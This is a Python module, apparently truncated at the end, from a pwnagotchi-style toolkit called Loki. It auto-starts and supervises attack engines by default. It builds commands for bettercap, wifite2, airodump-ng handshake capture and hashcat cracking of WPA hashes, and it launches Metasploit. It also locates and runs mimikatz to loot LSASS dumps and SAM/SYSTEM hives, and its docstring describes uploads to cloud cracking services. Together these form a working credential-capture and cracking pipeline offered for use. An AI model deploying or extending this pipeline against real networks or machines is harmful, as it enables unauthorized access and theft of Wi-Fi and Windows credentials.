"""Capture engine registry and auto-start supervisor for Loki.

Every capture engine from the Loki / pwnagotchi stack is registered here:

    daemons   bettercap, kismet, wifite2, airgeddon, airodump, metasploit,
              marauder, gps
    periodic  hcxtools (pcapng -> 22000), hashcat (22000 -> potfile),
              mimikatz (LSASS dump / SAM+SYSTEM hives -> mimikatz.potfile),
              h4x_tools (vil/H4X-Tools OSINT kit: tool catalog + direct CLI runs)
    helpers   wpa-sec upload/queue, onlinehashcrack upload/queue, wigle
              export/upload, webgpsmap (GPS + handshake map)

On `on_start` the supervisor finds which binaries exist, launches the ones
that are installed automatically (all engines default to `enabled = true`,
`auto_start = true`), restarts daemons with linear backoff when they exit,
schedules the periodic jobs, and publishes per-engine status plus the newest
cracked credentials in `shared_state["capture_engines"]`.

No engine is ever reported as missing: an absent binary starts a stdlib
Python stand-in (plugins/_standins.py) and the row reads `degraded` with the
one-step fix command, an unattached ESP32 reads `hardware`, and the cloud
helpers run a local queue marked `cloud-optional` until a key is configured.
On first start the supervisor also self-heals (re-checks PATH and runs
tools/install_capture_engines.sh in a background thread when a binary is
absent) and publishes a unified `shared_state["tools"]` list (16 engines plus
every loaded plugin, each with state, reason and one-step fix) for the web
stats/tools pages and the TFT pages.
"""

from __future__ import annotations

import glob
import json
import logging
import math
import os
import re
import shutil
import subprocess
import sys
import threading
import time
from dataclasses import dataclass
from pathlib import Path
from typing import Any, Callable

logger = logging.getLogger("loki.capture")

try:
    from plugins import _standins as standins
except Exception:  # loaded from a different working directory
    import importlib.util as _ilu

    _standins_path = Path(__file__).resolve().with_name("_standins.py")
    _spec = _ilu.spec_from_file_location("loki_standins", _standins_path)
    standins = _ilu.module_from_spec(_spec)
    _spec.loader.exec_module(standins)

try:
    from plugins.base import Plugin
except Exception:
    class Plugin:  # type: ignore[no-redef]
        def __init__(self, config=None):
            self.config = config

DEFAULT_RUN_DIR = "~/.local/share/loki/captures"
DEFAULT_IFACE = "wlan1"
DEFAULT_WORDLIST = "/home/loki/wordlists/my_custom_wordlist.txt"
INSTALL_SCRIPT_FIX = "bash tools/install_capture_engines.sh"

# msfconsole keepalive window: one hour by default, never more than a day.
# 2147483647 s overflows 32-bit sleep on the Pi and would pin the console.
METASPLOIT_SLEEP_DEFAULT = 3600.0
METASPLOIT_SLEEP_MAX = 86400.0
# Where the installer drops msfconsole when it is not on PATH yet.
METASPLOIT_EXTRA_DIRS = ("/opt/metasploit-framework/bin", "/usr/local/bin", "/usr/bin")

# Structured crack/handshake events for the msf automation consumer.
METASPLOIT_QUEUE_LIMIT = 64
METASPLOIT_QUEUE_FILE = "metasploit_queue.json"


# Paths and command builders

def resolve_paths(cfg: dict) -> dict[str, Path]:
    run_dir = Path(str(cfg.get("run_dir") or DEFAULT_RUN_DIR)).expanduser()
    handshakes = Path(str(cfg.get("handshake_dir") or (run_dir / "handshakes"))).expanduser()
    return {
        "run_dir": run_dir,
        "handshakes": handshakes,
        "pcapng": handshakes / "capture.pcapng",
        "pmkid": handshakes / "handshakes.22000",
        "hashcat_potfile": handshakes / "hashcat.potfile",
        "mimikatz_potfile": handshakes / "mimikatz.potfile",
        "loot": run_dir / "loot",
        "gps_track": run_dir / "gps-track.json",
        "map_dir": run_dir / "webgpsmap",
        "queue_dir": run_dir / "queue",
    }


def _iface(cfg: dict, env: dict) -> str:
    return str(cfg.get("iface") or env.get("iface") or DEFAULT_IFACE)


def _wordlist(cfg: dict, env: dict) -> str:
    return str(cfg.get("wordlist") or env.get("wordlist") or DEFAULT_WORDLIST)


# USB-serial bridges ESP32 boards enumerate as: WCH CH340/CH341/CH9102 (1a86),
# SiLabs CP210x (10c4), Espressif native USB (303a), FTDI (0403), Prolific
# (067b).  On Windows pyserial reports the VID, so a random CDC-ACM COM port
# (a controller, a phone) is not mistaken for a Marauder board.
ESP32_USB_SERIAL_VIDS = frozenset({0x1A86, 0x10C4, 0x303A, 0x0403, 0x067B})


def serial_ports() -> list[str]:
    """Serial ports that could be an ESP32 Marauder board.

    POSIX: /dev/ttyUSB* and /dev/ttyACM*.  Windows: pyserial's list_ports
    filtered to ESP32 USB-serial bridge VIDs when pyserial is installed, else
    the SERIALCOMM registry key (which carries no VID to filter on).
    """
    if os.name == "nt":
        try:
            from serial.tools import list_ports  # type: ignore
        except Exception:
            list_ports = None
        if list_ports is not None:
            found = list(list_ports.comports())
            matched = sorted({
                str(port.device)
                for port in found
                if port.device and getattr(port, "vid", None) in ESP32_USB_SERIAL_VIDS
            })
            if matched:
                return matched
            # No ESP32 bridge VID (a clone board, another CDC device): fall
            # back to every COM port so a real port is still tried, not none.
            return sorted(str(port.device) for port in found if getattr(port, "device", None))
        ports: list[str] = []
        try:
            import winreg  # type: ignore

            with winreg.OpenKey(winreg.HKEY_LOCAL_MACHINE, r"HARDWARE\DEVICEMAP\SERIALCOMM") as key:
                index = 0
                while True:
                    try:
                        _name, value, _kind = winreg.EnumValue(key, index)
                    except OSError:
                        break
                    if value:
                        ports.append(str(value))
                    index += 1
        except OSError:
            return []
        return sorted(set(ports))
    found = []
    for pattern in ("/dev/ttyUSB*", "/dev/ttyACM*"):
        found.extend(glob.glob(pattern))
    return sorted(set(found))


def marauder_port(cfg: dict) -> str:
    """Configured ESP32 Marauder serial port, else the first serial port found.

    Windows has no /dev/ttyUSB0: the configured COM port is kept when it is
    listed, otherwise the first COM port (SERIALCOMM registry / pyserial) is
    used, and the same fallback applies to a missing ttyUSB/ttyACM device.
    """
    port = str(cfg.get("port") or "/dev/ttyUSB0")
    if port and Path(port).exists():
        return port
    ports = serial_ports()
    if port in ports:
        return port
    return ports[0] if ports else port


def bettercap_pcap_path(paths: dict) -> Path:
    """File bettercap writes its captures to inside the handshakes dir."""
    return Path(paths["handshakes"]) / "bettercap.pcap"


def bettercap_caplets_dir(cfg: dict | None = None) -> Path:
    """Folder holding the bundled bettercap caplets (official + community)."""
    raw = str((cfg or {}).get("caplets_dir") or "").strip()
    if raw:
        path = Path(raw).expanduser()
        return path if path.is_absolute() else (Path(__file__).resolve().parent.parent / path)
    return Path(__file__).resolve().parent.parent / "caplets"


def bettercap_env(cfg: dict | None, base: dict | None = None) -> dict:
    """Environment for bettercap with CAPSPATH including Loki's caplets/."""
    env = dict(os.environ if base is None else base)
    root = bettercap_caplets_dir(cfg)
    paths = [part for part in str(env.get("CAPSPATH") or "").split(os.pathsep) if part]
    if root.is_dir():
        entry = str(root)
        if entry not in paths:
            paths.insert(0, entry)
    if paths:
        env["CAPSPATH"] = os.pathsep.join(paths)
    return env


def build_bettercap(cfg: dict, env: dict) -> list[str]:
    iface = _iface(cfg, env)
    script = cfg.get("eval") or (
        f'set wifi.handshakes.file "{bettercap_pcap_path(env["paths"])}"; '
        "wifi.recon on; net.probe on; events.stream off; ticker on"
    )
    argv = [env["binary"], "-iface", iface, "-eval", script]
    caplet = cfg.get("caplet")
    if isinstance(caplet, (list, tuple)):
        caplet = next((str(item) for item in caplet if str(item).strip()), "")
    if isinstance(caplet, str) and caplet.strip():
        argv.extend(["-caplet", caplet.strip()])
    return argv


def build_kismet(cfg: dict, env: dict) -> list[str]:
    log_dir = cfg.get("log_prefix") or str(env["paths"]["run_dir"] / "kismet")
    iface = str(cfg.get("iface") or _iface(cfg, env))
    return [
        env["binary"],
        "-c", f"{iface}:name=loki",
        "--no-ncurses",
        "--log-prefix", log_dir,
        "--log-types", "kismet,pcapng",
    ]


def build_wifite2(cfg: dict, env: dict) -> list[str]:
    argv = [
        env["binary"],
        "--interface", _iface(cfg, env),
        "--kill",
        "--no-crack",
    ]
    extra = cfg.get("args")
    if isinstance(extra, (list, tuple)):
        argv.extend(str(part) for part in extra if str(part))
    elif isinstance(extra, str) and extra.strip():
        import shlex

        argv.extend(shlex.split(extra))
    return argv


def build_airgeddon(cfg: dict, env: dict) -> list[str]:
    return [env["binary"], "--interface", _iface(cfg, env)]


def airodump_prefix_path(paths: dict) -> Path:
    """Prefix airodump-ng writes its rolling capture files under (prefix-01.cap)."""
    return Path(paths["handshakes"]) / "airodump"


def build_airodump(cfg: dict, env: dict) -> list[str]:
    """Continuous airodump-ng capture that feeds the rest of the pipeline.

    Channel-hops with --band and rewrites prefix-01.cap every write_interval
    seconds, so hcxtools/hashcat see new *.cap files in the
    handshakes dir without anyone pressing a key.
    """
    try:
        interval = int(float(cfg.get("write_interval", 30)))
    except (TypeError, ValueError):
        interval = 30
    argv = [
        env["binary"],
        "--band", str(cfg.get("band") or "abg"),
        "--output-format", str(cfg.get("output_format") or "pcap"),
        "--write", str(airodump_prefix_path(env["paths"])),
    ]
    if interval > 0:
        argv += ["--write-interval", str(interval)]
    channel = str(cfg.get("channel") or "").strip()
    if channel:
        argv += ["--channel", channel]
    # airodump-ng takes the interface as the trailing positional argument;
    # -i is --ivs (IVS-only capture) and conflicts with --output-format pcap.
    argv.append(_iface(cfg, env))
    return argv


def _split_eval_commands(script: str) -> list[str]:
    r"""Split an msfconsole eval the way `msfconsole -x` does.

    Mirrors Metasploit's Console#split_commands: ';' separates commands
    outside single/double quotes, a backslash escapes the next character (so
    `\;` never splits) and quotes/backslashes are kept for msfconsole itself.
    """
    parts: list[str] = []
    buf: list[str] = []
    quote = ""
    escape = False
    for ch in script:
        if escape:
            buf.append(ch)
            escape = False
        elif ch == "\\":
            buf.append(ch)
            escape = True
        elif quote:
            buf.append(ch)
            if ch == quote:
                quote = ""
        elif ch in ("'", '"'):
            quote = ch
            buf.append(ch)
        elif ch == ";":
            part = "".join(buf).strip()
            if part:
                parts.append(part)
            buf = []
        else:
            buf.append(ch)
    tail = "".join(buf).strip()
    if tail:
        parts.append(tail)
    return parts


def _format_sleep(seconds: float) -> str:
    if float(seconds).is_integer():
        return f"sleep {int(seconds)}"
    return f"sleep {seconds:g}"


def metasploit_script(cfg: dict) -> str:
    """Normalise the msfconsole eval into a bounded, restartable keepalive.

    The console runs the eval and then stays alive on a trailing `sleep N`.
    That sleep is clamped to [1, METASPLOIT_SLEEP_MAX] seconds so the console
    recycles cleanly (the supervisor relaunches a clean exit without spending
    the crash-restart budget) instead of blocking for 2147483647 s, which
    overflows 32-bit `sleep` on the Pi.  A missing/zero trailing sleep gets
    METASPLOIT_SLEEP_DEFAULT; every other command is kept verbatim.
    """
    raw = str(cfg.get("eval") or "workspace -a loki").strip().strip(";").strip()
    commands = _split_eval_commands(raw) or ["workspace -a loki"]
    last = commands[-1]
    match = re.match(r"^sleep(?:\s+([-+]?(?:[0-9]+\.?[0-9]*|\.[0-9]+)))?\s*$", last, re.IGNORECASE)
    if match:
        try:
            seconds = float(match.group(1)) if match.group(1) else 0.0
        except ValueError:
            seconds = 0.0
        if not math.isfinite(seconds) or seconds <= 0:
            seconds = METASPLOIT_SLEEP_DEFAULT
        seconds = min(max(seconds, 1.0), METASPLOIT_SLEEP_MAX)
        commands[-1] = _format_sleep(seconds)
    else:
        commands.append(_format_sleep(METASPLOIT_SLEEP_DEFAULT))
    return "; ".join(commands)


def build_metasploit(cfg: dict, env: dict) -> list[str]:
    # msfconsole runs the eval script then stays alive on the trailing sleep.
    return [env["binary"], "-q", "-x", metasploit_script(cfg)]


# Environment the Rapid7 msfconsole.bat wrapper clears / prepends before it
# runs `ruby %FRAMEWORK%\msfconsole %*` (metasploit-omnibus msfwrapper.bat.erb).
OMNIBUS_WRAPPER_ENV_CLEAR = ("GEM_HOME", "GEM_PATH", "GEM_ROOT", "RUBY_ENGINE", "RUBY_ROOT")


def omnibus_wrapper_command(argv: list[str]) -> list[str] | None:
    r"""Resolve a Rapid7 omnibus .bat/.cmd shim to its embedded ruby + script.

    The Windows installer's bin\msfconsole.bat is a thin wrapper around
    embedded\bin\ruby.exe and embedded\framework\msfconsole, run through
    cmd.exe with `setlocal enabledelayedexpansion`.  cmd.exe re-parses %*:
    `!` is eaten, %VAR% expands and an eval mixing quotes with &|<> breaks.
    When the embedded layout is present, call ruby.exe on the framework script
    directly (CreateProcess argv, no cmd.exe at all).  Returns None when the
    layout is absent; the caller then falls back to the cmd.exe wrapper.
    """
    if not argv:
        return None
    shim = Path(argv[0])
    if shim.suffix.lower() not in (".bat", ".cmd") or not shim.is_file():
        return None
    embedded = shim.parent.parent / "embedded"
    ruby = embedded / "bin" / "ruby.exe"
    if not ruby.is_file():
        return None
    script = embedded / "framework" / shim.stem
    if not script.is_file():
        script = embedded / "bin" / shim.stem
        if not script.is_file():
            return None
    return [str(ruby), str(script), *argv[1:]]


def spawn_env(command: Any, base: dict | None = None) -> dict | None:
    r"""Environment for an omnibus direct-ruby launch, else None.

    Mirrors what msfconsole.bat does before `ruby ... %*`: clears GEM_*/RUBY_*
    so a system Ruby install cannot leak in, and puts embedded\bin first on
    PATH.  Returns None for every other command (the caller passes no env=).
    """
    if not isinstance(command, (list, tuple)) or len(command) < 2:
        return None
    exe = Path(str(command[0]))
    if exe.name.lower() != "ruby.exe" or exe.parent.name.lower() != "bin":
        return None
    embedded = exe.parent.parent
    if not (embedded / "framework").is_dir() and not (embedded / "bin").is_dir():
        return None
    env = dict(os.environ if base is None else base)
    for key in list(env):
        if key.upper() in OMNIBUS_WRAPPER_ENV_CLEAR:
            env.pop(key, None)
    path_key = next((k for k in env if k.upper() == "PATH"), "PATH")
    env[path_key] = str(exe.parent) + os.pathsep + env.get(path_key, "")
    return env


def spawn_command(cmd: list[str], platform: str | None = None,
                  comspec: str | None = None) -> list[str] | str:
    """Return the command handed to Popen for an argv list.

    POSIX passes the list straight to execve, so no shell ever sees the
    msfconsole eval.  On Windows the Metasploit installer ships msfconsole as
    a .bat shim; CreateProcess runs that through cmd.exe, which parses quotes
    differently from the MSVCRT argv rules Popen's list quoting assumes.  An
    omnibus shim is bypassed entirely (embedded ruby.exe + framework script,
    see omnibus_wrapper_command); any other .bat/.cmd shim gets the line
    quoted once with list2cmdline and wrapped in
    `cmd /d /s /c "<line>"`, the form cmd.exe strips correctly.
    """
    argv = [str(part) for part in cmd]
    if not argv:
        return argv
    plat = os.name if platform is None else platform
    if plat != "nt":
        return argv
    suffix = Path(argv[0]).suffix.lower()
    if not suffix:
        # A bare "msfconsole" resolves through PATHEXT to the .bat shim.
        resolved = shutil.which(argv[0])
        if resolved:
            argv[0] = resolved
            suffix = Path(resolved).suffix.lower()
    if suffix not in (".bat", ".cmd"):
        return argv
    direct = omnibus_wrapper_command(argv)
    if direct is not None:
        return direct
    shell = comspec or os.environ.get("COMSPEC") or "cmd.exe"
    line = subprocess.list2cmdline(argv)
    return f'{subprocess.list2cmdline([shell])} /d /s /c "{line}"'


def build_marauder(cfg: dict, env: dict) -> list[str]:
    port = marauder_port(cfg)
    command = str(cfg.get("command") or "scanall")
    return [env["binary"], "--port", port, "--command", command]


def _capture_files(paths: dict) -> list[Path]:
    handshakes = Path(paths["handshakes"])
    if not handshakes.exists():
        return []
    files: list[Path] = []
    for pattern in ("*.pcap", "*.pcapng", "*.cap", "*.22000"):
        files.extend(handshakes.glob(pattern))
    return sorted(set(p for p in files if p.is_file()))


def _hcxtools_input(paths: dict) -> Path | None:
    pcapng = Path(paths["pcapng"])
    if pcapng.exists():
        return pcapng
    for path in _capture_files(paths):
        if path.suffix.lower() in (".pcap", ".pcapng", ".cap"):
            return path
    return None


def build_hcxtools(cfg: dict, env: dict) -> list[str] | None:
    source = _hcxtools_input(env["paths"])
    if source is None:
        return None
    return [env["binary"], "-o", str(env["paths"]["pmkid"]), str(source)]


def build_hashcat(cfg: dict, env: dict) -> list[str] | None:
    pmkid = env["paths"]["pmkid"]
    if not Path(pmkid).exists():
        return None
    return [
        env["binary"],
        "-m", "22000",
        str(pmkid),
        _wordlist(cfg, env),
        "--potfile-path", str(env["paths"]["hashcat_potfile"]),
        "--quiet",
    ]


def build_gps(cfg: dict, env: dict) -> list[str]:
    track = env["paths"]["gps_track"]
    return [env["binary"], "-w", "-o", str(track)]


# Mimikatz: Windows credential loot (LSASS minidumps + SAM/SYSTEM hives)

MIMIKATZ_LOOT_EXTS = (".dmp", ".mdmp")
MIMIKATZ_HIVE_EXTS = ("", ".hiv", ".reg", ".save")
MIMIKATZ_SEEN_FILE = "mimikatz_seen.json"
MIMIKATZ_SEEN_LIMIT = 256
MIMIKATZ_STANDIN_FILE = "mimikatz-standin.json"

# Mimikatz source clone: git clone https://github.com/gentilkiwi/mimikatz into
# the Loki checkout (the Pi keeps it in /opt/loki, so it lands in
# /opt/loki/mimikatz).  The clone is source; the exe comes from the Visual
# Studio build (x64/mimikatz.exe, Win32/mimikatz.exe) or from an extracted
# mimikatz_trunk.zip release copied into the clone (x64/mimikatz.exe on top).

MIMIKATZ_CLONE_DEFAULT_ROOTS = ("/opt/loki",)
MIMIKATZ_CLONE_HINTS = (
    "mimikatz.sln", "trunk.lst", "kiwi_passwords.yar", "mimikatz/mimikatz.c",
)
MIMIKATZ_CLONE_EXE_PATHS = (
    "x64/mimikatz.exe",
    "x64/Release/mimikatz.exe",
    "x64/Debug/mimikatz.exe",
    "Win32/mimikatz.exe",
    "Win32/Release/mimikatz.exe",
    "Release/mimikatz.exe",
    "Debug/mimikatz.exe",
    "mimikatz.exe",
)
MIMIKATZ_CLONE_SUBDIRS = ("tools", "src", "vendor", "third_party", "external", "opt", "local")
MIMIKATZ_CLONE_SKIP_DIRS = frozenset({".git", ".venv", "venv", "node_modules", "__pycache__", "docs"})
MIMIKATZ_WINE_NAMES = ("wine64", "wine")


def _same_path(left: Any, right: Any) -> bool:
    """Case/separator-insensitive comparison of two filesystem paths."""
    a = str(left or "").strip()
    b = str(right or "").strip()
    if not a or not b:
        return False
    try:
        return os.path.normcase(os.path.abspath(a)) == os.path.normcase(os.path.abspath(b))
    except (OSError, ValueError):
        return False


def mimikatz_clone_roots(cfg: dict | None = None) -> list[tuple[Path, str]]:
    """Directories searched for a mimikatz git clone, with a source label.

    Explicit config first (clone_dir / clone_dirs), then /opt/loki (where the
    Pi keeps the Loki checkout) and the checkout this module lives in.
    clone_discovery = false turns the search off.
    """
    cfg = cfg if isinstance(cfg, dict) else {}
    if cfg.get("clone_discovery") is False:
        return []
    roots: list[tuple[Path, str]] = []

    def add(raw: Any, source: str) -> None:
        if isinstance(raw, str) and raw.strip():
            roots.append((Path(raw.strip()).expanduser(), source))
        elif isinstance(raw, (list, tuple)):
            for item in raw:
                if isinstance(item, str) and item.strip():
                    roots.append((Path(item.strip()).expanduser(), source))

    add(cfg.get("clone_dir") or cfg.get("clone_path"), "config")
    add(cfg.get("clone_dirs"), "config")
    for item in MIMIKATZ_CLONE_DEFAULT_ROOTS:
        roots.append((Path(item), "opt"))
    try:
        roots.append((Path(__file__).resolve().parent.parent, "repo"))
    except OSError:
        pass
    seen: set[str] = set()
    unique: list[tuple[Path, str]] = []
    for path, source in roots:
        key = os.path.normcase(str(path))
        if key in seen:
            continue
        seen.add(key)
        unique.append((path, source))
    return unique


def _is_mimikatz_clone_dir(path: Path) -> bool:
    """True when *path* looks like a gentilkiwi/mimikatz git clone."""
    try:
        if not path.is_dir():
            return False
    except OSError:
        return False
    named = "mimikatz" in path.name.lower()
    try:
        git_config = path / ".git" / "config"
        if git_config.is_file():
            try:
                text = git_config.read_text(encoding="utf-8", errors="replace")
            except OSError:
                text = ""
            if "mimikatz" in text.lower():
                return True
        if named and (path / ".git").exists():
            return True
        if named:
            for hint in MIMIKATZ_CLONE_HINTS:
                if (path / hint).exists():
                    return True
    except OSError:
        return False
    # a checkout without .git (zip extract, submodule) still has the solution
    return (path / "mimikatz.sln").exists() or (path / "mimikatz" / "mimikatz.c").exists()


def mimikatz_clone_exe(clone_dir: Path | str) -> Path | None:
    """The mimikatz.exe inside a clone (release x64/ preferred), or None."""
    base = Path(clone_dir)
    for rel in MIMIKATZ_CLONE_EXE_PATHS:
        candidate = base / rel
        try:
            if candidate.is_file():
                return candidate
        except OSError:
            continue
    ranked: list[tuple[int, int, str, Path]] = []
    for pattern in ("*/mimikatz.exe", "*/*/mimikatz.exe", "*/*/*/mimikatz.exe"):
        try:
            matches = list(base.glob(pattern))
        except OSError:
            continue
        for candidate in matches:
            try:
                if not candidate.is_file():
                    continue
            except OSError:
                continue
            parts = candidate.relative_to(base).parts
            if any(part in MIMIKATZ_CLONE_SKIP_DIRS for part in parts[:-1]):
                continue
            rank = 0 if "x64" in parts else 1
            ranked.append((rank, len(parts), str(candidate).lower(), candidate))
    if ranked:
        ranked.sort(key=lambda item: (item[0], item[1], item[2]))
        return ranked[0][3]
    return None


def _mimikatz_clone_candidates(root: Path) -> list[Path]:
    """Clone dirs at *root*, one level below it (and under common sub-dirs)."""
    found: list[Path] = []
    if _is_mimikatz_clone_dir(root):
        return [root]
    try:
        children = sorted(root.iterdir(), key=lambda item: item.name.lower())
    except OSError:
        return found
    for child in children:
        name = child.name
        if name.startswith(".") or name in MIMIKATZ_CLONE_SKIP_DIRS:
            continue
        try:
            if not child.is_dir():
                continue
        except OSError:
            continue
        if _is_mimikatz_clone_dir(child):
            found.append(child)
            continue
        if "mimikatz" in name.lower() and (child / ".git").exists():
            found.append(child)
            continue
        if name.lower() in MIMIKATZ_CLONE_SUBDIRS:
            try:
                nested = sorted(child.iterdir(), key=lambda item: item.name.lower())
            except OSError:
                continue
            for grand in nested:
                if grand.name.startswith(".") or grand.name in MIMIKATZ_CLONE_SKIP_DIRS:
                    continue
                if _is_mimikatz_clone_dir(grand):
                    found.append(grand)
    return found


def find_mimikatz_clone(cfg: dict | None = None) -> dict | None:
    """Locate the mimikatz git clone (default roots: /opt/loki, this checkout).

    Returns {"path", "source", "exe", "exe_rel", "git"} or None.  When several
    clones exist the one carrying a mimikatz.exe wins.
    """
    ranked: list[tuple[int, str, Path, str, Path | None]] = []
    seen: set[str] = set()
    for root, source in mimikatz_clone_roots(cfg):
        for path in _mimikatz_clone_candidates(root):
            try:
                key = os.path.normcase(str(path.resolve()))
            except OSError:
                key = os.path.normcase(str(path))
            if key in seen:
                continue
            seen.add(key)
            exe = mimikatz_clone_exe(path)
            ranked.append((0 if exe is not None else 1, str(path).lower(), path, source, exe))
    if not ranked:
        return None
    ranked.sort(key=lambda item: (item[0], item[1]))
    _rank, _name, path, source, exe = ranked[0]
    exe_rel = ""
    if exe is not None:
        try:
            exe_rel = exe.relative_to(path).as_posix()
        except ValueError:
            exe_rel = exe.name
    return {
        "path": str(path),
        "source": source,
        "exe": str(exe) if exe is not None else "",
        "exe_rel": exe_rel,
        "git": (path / ".git").exists(),
    }


def mimikatz_wine(cfg: dict | None = None, posix: bool | None = None) -> str | None:
    """wine executable for a Windows mimikatz.exe on Linux (None on Windows).

    config "wine = <path>" overrides the lookup; "wine = false" disables it.
    """
    cfg = cfg if isinstance(cfg, dict) else {}
    explicit = cfg.get("wine")
    if isinstance(explicit, str) and explicit.strip():
        return explicit.strip()
    if explicit is False:
        return None
    if posix is None:
        posix = os.name != "nt"
    if not posix:
        return None
    for name in MIMIKATZ_WINE_NAMES:
        found = shutil.which(name)
        if found:
            return found
    return None


def mimikatz_clone_binary(cfg: dict | None = None, posix: bool | None = None) -> str | None:
    """The clone's mimikatz.exe when it can launch here (needs wine on Linux).

    Wired as EngineSpec.discover, so a clone put in the checkout wins over the
    PATH binaries while it is launchable; otherwise PATH (pypykatz, apt
    mimikatz) and the Python stand-in take over.
    """
    clone = find_mimikatz_clone(cfg)
    if not clone or not clone.get("exe"):
        return None
    exe = str(clone["exe"])
    if posix is None:
        posix = os.name != "nt"
    if posix and exe.lower().endswith(".exe") and not mimikatz_wine(cfg, posix=True):
        return None
    return exe


def mimikatz_clone_info(cfg: dict | None = None, posix: bool | None = None) -> dict:
    """JSON-safe record of the clone: found, path, exe, wine, launchable, via."""
    if posix is None:
        posix = os.name != "nt"
    clone = find_mimikatz_clone(cfg)
    if not clone:
        return {"found": False}
    wine = mimikatz_wine(cfg, posix=posix)
    exe = str(clone.get("exe") or "")
    launchable = bool(exe) and (not posix or bool(wine))
    via = ""
    if exe:
        via = ("wine" if wine else "no-wine") if posix else "exe"
    return {
        "found": True,
        "path": clone["path"],
        "source": clone["source"],
        "exe": exe,
        "exe_rel": str(clone.get("exe_rel") or ""),
        "git": bool(clone.get("git")),
        "wine": wine or "",
        "launchable": launchable,
        "via": via,
    }


def mimikatz_clone_line(clone: dict | None) -> str:
    """One-line tools-list description of a discovered mimikatz clone."""
    info = clone if isinstance(clone, dict) else {}
    path = str(info.get("path") or "")
    exe_rel = str(info.get("exe_rel") or "")
    if not path:
        return ""
    if exe_rel:
        line = f"{path} · {exe_rel}"
        via = str(info.get("via") or "")
        if via == "wine":
            line += " · wine"
        elif via == "no-wine":
            line += " · wine missing"
        return line
    return f"{path} · source only — add x64/mimikatz.exe"


def mimikatz_clone_fix(clone: dict | None) -> str:
    """One-step hint for a clone that cannot launch a mimikatz.exe yet."""
    info = clone if isinstance(clone, dict) else {}
    if info.get("launchable"):
        return "none — running"
    if info.get("exe_rel"):
        return "sudo apt-get install -y wine64 (or: python3 -m pip install --user --break-system-packages pypykatz)"
    return "add x64/mimikatz.exe from a mimikatz release to the clone, or install pypykatz"



# H4X-Tools (https://github.com/vil/H4X-Tools): modular OSINT / recon /
# scraping toolkit (GPL-3.0, Python 3.10+).  Clone it into the Loki checkout
# (the Pi keeps it in /opt/loki, so it lands in /opt/loki/h4x-tools).  The
# entry point is h4xtools.py: `--list-tools --no-internet-check` prints the
# tool catalog and exits, and direct flags (--ip HOST, --whois DOMAIN,
# --port HOST --port-range N, --wifi-finder, --local-users, ...) run one tool.

H4X_TOOLS_REPO = "https://github.com/vil/H4X-Tools"
H4X_TOOLS_CLONE_DEFAULT_ROOTS = ("/opt/loki", "/opt")
H4X_TOOLS_ENTRY = "h4xtools.py"
H4X_TOOLS_SUBDIRS = ("tools", "src", "vendor", "third_party", "external", "opt", "local", "repos", "loki-engines")
H4X_TOOLS_SKIP_DIRS = frozenset({".git", ".venv", "venv", "node_modules", "__pycache__", "docs", ".tox"})
H4X_TOOLS_VENV_PYTHONS = (
    ".venv/bin/python", ".venv/bin/python3", ".venv/Scripts/python.exe",
    "venv/bin/python", "venv/Scripts/python.exe",
)
H4X_TOOLS_OUT_DIR = "h4x"
H4X_TOOLS_STANDIN_FILE = "h4x-standin.json"
H4X_TOOLS_CATALOG_FILE = "h4x_tools_catalog.json"
H4X_TOOLS_LAST_FILE = "h4x_tools_last.txt"
H4X_TOOLS_DEFAULT_ARGS = ("--list-tools", "--no-internet-check")
H4X_TOOLS_INTERVAL = 600.0
H4X_TOOLS_DEPS_CACHE: dict = {}
H4X_TOOLS_DEPS_TTL = 30.0


def h4x_tools_out_dir(cfg: dict | None, paths: dict) -> Path:
    """Directory for H4X-Tools output (<run_dir>/h4x; config out_dir overrides)."""
    raw = str((cfg or {}).get("out_dir") or "").strip()
    if raw:
        return Path(raw).expanduser()
    return Path(paths["run_dir"]) / H4X_TOOLS_OUT_DIR


def h4x_tools_clone_roots(cfg: dict | None = None) -> list[tuple[Path, str]]:
    """Directories searched for a vil/H4X-Tools git clone, with a source label.

    Explicit config first (clone_dir / clone_dirs), then /opt/loki and /opt,
    the home directory (and Downloads / Desktop / Documents) and the checkout
    this module lives in.  clone_discovery = false turns the search off.
    """
    cfg = cfg if isinstance(cfg, dict) else {}
    if cfg.get("clone_discovery") is False:
        return []
    roots: list[tuple[Path, str]] = []

    def add(raw: Any, source: str) -> None:
        if isinstance(raw, str) and raw.strip():
            roots.append((Path(raw.strip()).expanduser(), source))
        elif isinstance(raw, (list, tuple)):
            for item in raw:
                if isinstance(item, str) and item.strip():
                    roots.append((Path(item.strip()).expanduser(), source))

    add(cfg.get("clone_dir") or cfg.get("clone_path"), "config")
    add(cfg.get("clone_dirs"), "config")
    for item in H4X_TOOLS_CLONE_DEFAULT_ROOTS:
        roots.append((Path(item), "opt"))
    try:
        home = Path.home()
        roots.append((home, "home"))
        for sub in ("Downloads", "Desktop", "Documents"):
            roots.append((home / sub, "home"))
    except (RuntimeError, OSError):
        pass
    try:
        roots.append((Path(__file__).resolve().parent.parent, "repo"))
    except OSError:
        pass
    seen: set[str] = set()
    unique: list[tuple[Path, str]] = []
    for path, source in roots:
        key = os.path.normcase(str(path))
        if key in seen:
            continue
        seen.add(key)
        unique.append((path, source))
    return unique


def _is_h4x_tools_clone_dir(path: Path) -> bool:
    """True when *path* looks like a vil/H4X-Tools checkout."""
    try:
        if not path.is_dir():
            return False
    except OSError:
        return False
    entry = path / H4X_TOOLS_ENTRY
    try:
        if entry.is_file() and (path / "tools" / "base.py").is_file():
            return True
        git_config = path / ".git" / "config"
        if git_config.is_file():
            try:
                text = git_config.read_text(encoding="utf-8", errors="replace")
            except OSError:
                text = ""
            low = text.lower()
            if "h4x-tools" in low or "vil/h4x" in low:
                return True
        named = "h4x" in path.name.lower()
        if named and entry.is_file():
            return True
        if named and (path / ".git").exists() and (path / "tools").is_dir():
            return True
    except OSError:
        return False
    return False


def h4x_tools_clone_entry(clone_dir: Path | str) -> Path | None:
    """The h4xtools.py entry point inside a clone, or None."""
    candidate = Path(clone_dir) / H4X_TOOLS_ENTRY
    try:
        return candidate if candidate.is_file() else None
    except OSError:
        return None


def h4x_tools_python(clone_dir: Path | str | None = None, cfg: dict | None = None) -> str | None:
    """Interpreter for h4xtools.py: clone .venv, then config python, then PATH."""
    cfg = cfg if isinstance(cfg, dict) else {}
    explicit = cfg.get("python") or cfg.get("python_bin")
    if isinstance(explicit, str) and explicit.strip():
        return explicit.strip()
    if clone_dir:
        base = Path(clone_dir)
        for rel in H4X_TOOLS_VENV_PYTHONS:
            candidate = base / rel
            try:
                if candidate.is_file():
                    return str(candidate)
            except OSError:
                continue
    for name in ("python", "python3"):
        found = shutil.which(name)
        # Windows ships a "python3.exe" Store alias that only opens the Store.
        if found and "windowsapps" not in str(found).lower():
            return found
